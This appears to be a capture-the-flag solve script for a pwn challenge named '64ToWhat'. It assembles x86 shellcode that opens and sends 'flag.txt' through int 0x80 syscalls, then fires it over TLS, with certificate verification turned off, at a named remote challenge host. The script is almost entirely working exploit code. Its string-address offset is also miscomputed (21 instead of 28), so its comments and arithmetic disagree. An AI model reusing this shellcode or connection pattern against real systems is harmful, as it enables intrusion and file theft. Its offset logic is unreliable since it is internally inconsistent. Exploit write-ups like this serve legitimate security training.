#!/usr/bin/env python3
"""
64ToWhat - standalone remote exploit.

Usage:  python3 solve.py
Requires: pwntools (optional; this version uses only the standard library + ssl).

What it does:
  1. Builds 37 bytes of shellcode that use the 32-bit compatibility syscall path
     (int 0x80) with i386 syscall numbers:
        open("flag.txt", 0)          -> i386 nr 5
        sendfile(1, fd, NULL, 0x1000)-> i386 nr 187
  2. Connects to the remote instance over TLS and sends the shellcode.
  3. The flag is written to stdout by sendfile and read back.
"""
import socket
import ssl
import struct

HOST = "1l6aksylw271jxoscga0lq-pwn-64towhat.instances.bsides.shellmates.club"
PORT = 443

CODE = 0x40404000  # fixed address the challenge mmaps our shellcode at

# --- build the shellcode ---------------------------------------------------
# We must keep it within 0x28 (40) bytes.
#
#   mov  ebx, <addr of "flag.txt">   ; filename pointer
#   xor  ecx, ecx                   ; O_RDONLY = 0
#   push 5 ; pop rax                ; i386 sys_open = 5
#   cdq                             ; edx = 0 (third arg)
#   int 0x80                        ; -> fd in eax
#   mov  ecx, eax                   ; sendfile in_fd = fd
#   push 1 ; pop rbx                ; sendfile out_fd = 1 (stdout)
#   mov  esi, 0x1000                ; sendfile count
#   mov  al, 187                    ; i386 sys_sendfile = 187
#   int 0x80                        ; write flag to stdout
#   ret
#   .asciz "flag.txt"
prefix_len = 4 + 2 + 2 + 1 + 2 + 2 + 3 + 2 + 2 + 1  # = 21 bytes before string
addr = CODE + prefix_len
shellcode = (
    b"\xbb" + struct.pack("<I", addr) +   # mov ebx, addr        (5)
    b"\x31\xc9" +                         # xor ecx, ecx         (2)
    b"\x6a\x05\x58" +                     # push 5; pop rax      (3)
    b"\x99" +                             # cdq                  (1)
    b"\xcd\x80" +                         # int 0x80             (2)
    b"\x89\xc1" +                         # mov ecx, eax         (2)
    b"\x6a\x01\x5b" +                     # push 1; pop rbx      (3)
    b"\xbe\x00\x10\x00\x00" +             # mov esi, 0x1000      (5)
    b"\xb0\xbb" +                         # mov al, 187          (2)
    b"\xcd\x80" +                         # int 0x80             (2)
    b"\xc3" +                             # ret                  (1)
    b"flag.txt\x00"                       # string               (9)
)
assert len(shellcode) <= 0x28, len(shellcode)
print(f"[*] shellcode length = {len(shellcode)} bytes")

# --- connect ---------------------------------------------------------------
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((HOST, PORT), timeout=10),
                    server_hostname=HOST)
s.settimeout(5)

banner = b""
while b"Shellcode: " not in banner:
    chunk = s.recv(4096)
    if not chunk:
        break
    banner += chunk

s.sendall(shellcode)

out = b""
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        out += chunk
except socket.timeout:
    pass
s.close()

print(out.decode("utf-8", "replace"))
